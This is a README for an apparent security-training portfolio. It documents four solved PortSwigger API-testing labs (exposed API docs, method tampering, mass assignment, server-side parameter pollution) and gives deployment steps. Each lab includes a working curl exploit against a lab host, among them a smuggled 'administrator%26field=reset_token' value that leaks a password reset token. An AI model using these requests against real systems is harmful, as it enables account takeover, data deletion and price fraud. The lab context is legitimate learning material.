# API Security Lab — PortSwigger API Testing Portfolio

> **Author:** Muhammed Abdulazeez  
> **Track:** PortSwigger Web Security Academy — API Testing  
> **Completion:** 4 / 4 Documented Labs Solved (62 Unique Burp Suite & Browser Captures)

An interactive single-page security research portfolio documenting my walkthroughs, HTTP/2 Burp Suite captures, remediation controls, and playable browser + Repeater sandboxes for the PortSwigger API Testing curriculum.

---

## Lab Progress Tracker (4 / 4 Solved)

| # | Lab Title | Category | Difficulty | Status |
|---|-----------|----------|------------|--------|
| 01 | Exploiting an API endpoint using documentation | API Documentation | Apprentice | Solved |
| 02 | Finding and exploiting an unused API endpoint | Identifying API Endpoints | Apprentice | Solved |
| 03 | Exploiting a mass assignment vulnerability | Mass Assignment | Practitioner | Solved |
| 04 | Exploiting server-side parameter pollution in a query string | Server-Side Parameter Pollution | Practitioner | Solved |

---

## Lab Writeups & Attack Chains

### Lab 01: Exploiting an API endpoint using documentation

- **Status:** Solved
- **Difficulty:** Apprentice
- **CWE:** CWE-284 · Improper Access Control
- **Target Host:** `0aa100fc033c115680072b3a00350085.web-security-academy.net`
- **Provided Credentials:** `wiener:peter`
- **Objective:** Discover the exposed interactive API documentation and remove the `carlos` user account.

**Attack Chain:**
1. Signed in as `wiener:peter` at `/login` and submitted a profile email change on `/my-account`.
2. Captured `PATCH /api/user/wiener` (`200 OK`, JSON response) in Burp Suite Professional HTTP History.
3. Stripped path segments in Repeater: `PATCH /api/user` returned `400 Bad Request`, and `PATCH /api` returned `302 Found -> Location: /api/`.
4. Opened `/api/` to inspect the exposed interactive REST documentation, then sent `DELETE /api/user/carlos` under `wiener`’s session (`200 OK`, missing authorization check).

```bash
curl -vgw "\n" -X DELETE \
  'https://0aa100fc033c115680072b3a00350085.web-security-academy.net/api/user/carlos' \
  -H 'Cookie: session=<YOUR_SESSION_COOKIE>' \
  -d '{}'
```

---

### Lab 02: Finding and exploiting an unused API endpoint

- **Status:** Solved
- **Difficulty:** Apprentice
- **CWE:** CWE-284 · HTTP Method Tampering
- **Target Host:** `0a1d00f103454e11810ad90600e40017.web-security-academy.net`
- **Provided Credentials:** `wiener:peter`
- **Objective:** Locate an undocumented price-modification method to purchase the `Lightweight l33t Leather Jacket` ($1337.00) with $0.00 store credit.

**Attack Chain:**
1. Viewed `/product?productId=1` and isolated `GET /api/products/1/price` in Burp Repeater.
2. Probed supported HTTP verbs with `OPTIONS /api/products/1/price`, receiving `405 Method Not Allowed` with `Allow: GET, PATCH`.
3. Signed in as `wiener:peter` to satisfy session authentication (`401 Unauthorized` without cookie).
4. Used server validation errors on `productId=2` (`Only 'application/json' Content-Type is supported`, `500` on empty body, `Could not parse JSON`) to construct `{"price":0}`.
5. Sent `PATCH /api/products/1/price` with `{"price":0}` (`200 OK · {"price":"$0.00"}`) and completed checkout.

```bash
curl -vgw "\n" -X PATCH \
  'https://0a1d00f103454e11810ad90600e40017.web-security-academy.net/api/products/1/price' \
  -H 'Cookie: session=<YOUR_SESSION_COOKIE>' \
  -H 'Content-Type: application/json' \
  -d '{"price":0}'
```

---

### Lab 03: Exploiting a mass assignment vulnerability

- **Status:** Solved
- **Difficulty:** Practitioner
- **CWE:** CWE-915 · Mass Assignment
- **Target Host:** `0a5b004f031d111581fe1676006d0024.web-security-academy.net`
- **Provided Credentials:** `wiener:peter`
- **Objective:** Identify a mass assignment weakness in `/api/checkout` to purchase the `Lightweight l33t Leather Jacket` with $0.00 credit.

**Attack Chain:**
1. Signed in as `wiener:peter`, added `productId=1` to `/cart`, and clicked **Place order** (`POST /api/checkout` redirected to `/cart?err=INSUFFICIENT_FUNDS`).
2. Replayed `GET /api/checkout` in Repeater, uncovering the internal `"chosen_discount":{"percentage":0}` object returned alongside `chosen_products`.
3. Resolved a JSON syntax error flagged by the parser (`Expected '}' but got ',' at [line 5, column 50]`) and tested numeric `percentage: 100`.
4. Submitted `POST /api/checkout` with `"chosen_discount":{"percentage":100}` -> `201 Created` (`Location: /cart/order-confirmation?order-confirmed=true`).

```bash
curl -vgw "\n" -X POST \
  'https://0a5b004f031d111581fe1676006d0024.web-security-academy.net/api/checkout' \
  -H 'Cookie: session=<YOUR_SESSION_COOKIE>' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  -d '{"chosen_products":[{"product_id":"1","quantity":1}],"chosen_discount":{"percentage":100}}'
```

---

### Lab 04: Exploiting server-side parameter pollution in a query string

- **Status:** Solved
- **Difficulty:** Practitioner
- **CWE:** CWE-20 · Improper Input Validation
- **Target Host:** `0a06008103597abb8100acfe009b0035.web-security-academy.net`
- **Objective:** Obtain the `administrator` password reset token via server-side query-string parameter pollution, sign in as `administrator`, and delete `carlos`.

**Attack Chain:**
1. Submitted `administrator` at `/forgot-password` -> `200 OK {"type":"email","result":"*****@normal-user.net"}`.
2. Tested `%26x=y` (`400 Parameter is not supported.`) and `%23` truncation (`400 Field not specified.`) in Burp Repeater, confirming first-parameter precedence on the internal API query string.
3. Inspected `GET /static/js/forgotPassword.js`, finding the backend field name `reset_token`.
4. Requested `username=administrator%26field=reset_token` -> retrieved `8rbji4sx6wj6nezdvro7a8xjijdwaosp`, reset the `administrator` password, signed in, and removed `carlos` from `/admin`.

```bash
curl -vgw "\n" -X POST \
  'https://0a06008103597abb8100acfe009b0035.web-security-academy.net/forgot-password' \
  -H 'Cookie: session=<YOUR_SESSION_COOKIE>' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-raw 'csrf=<CSRF_TOKEN>&username=administrator%26field=reset_token'
```

---

## Local Development

```bash
npm install
npm run dev
```

Build and type-check locally before pushing:

```bash
npm run lint
npm run build
```

---

## Deploying to Vercel

This project includes a pre-configured `vercel.json` (`framework: "vite"`, `outputDirectory: "dist"`, SPA fallback rewrites, and immutable asset caching for `/assets/*`).

### Option 1: GitHub + Vercel Dashboard (Recommended)
1. Push this repository to GitHub (make sure `README.md`, `vercel.json`, and `public/assets/` are committed).
2. In [Vercel](https://vercel.com/new), click **Add New Project** and import your GitHub repository.
3. Vercel automatically detects **Vite** (`npm run build` -> `dist`). Click **Deploy**.

### Option 2: Vercel CLI
```bash
npm i -g vercel
vercel login
vercel --prod
```
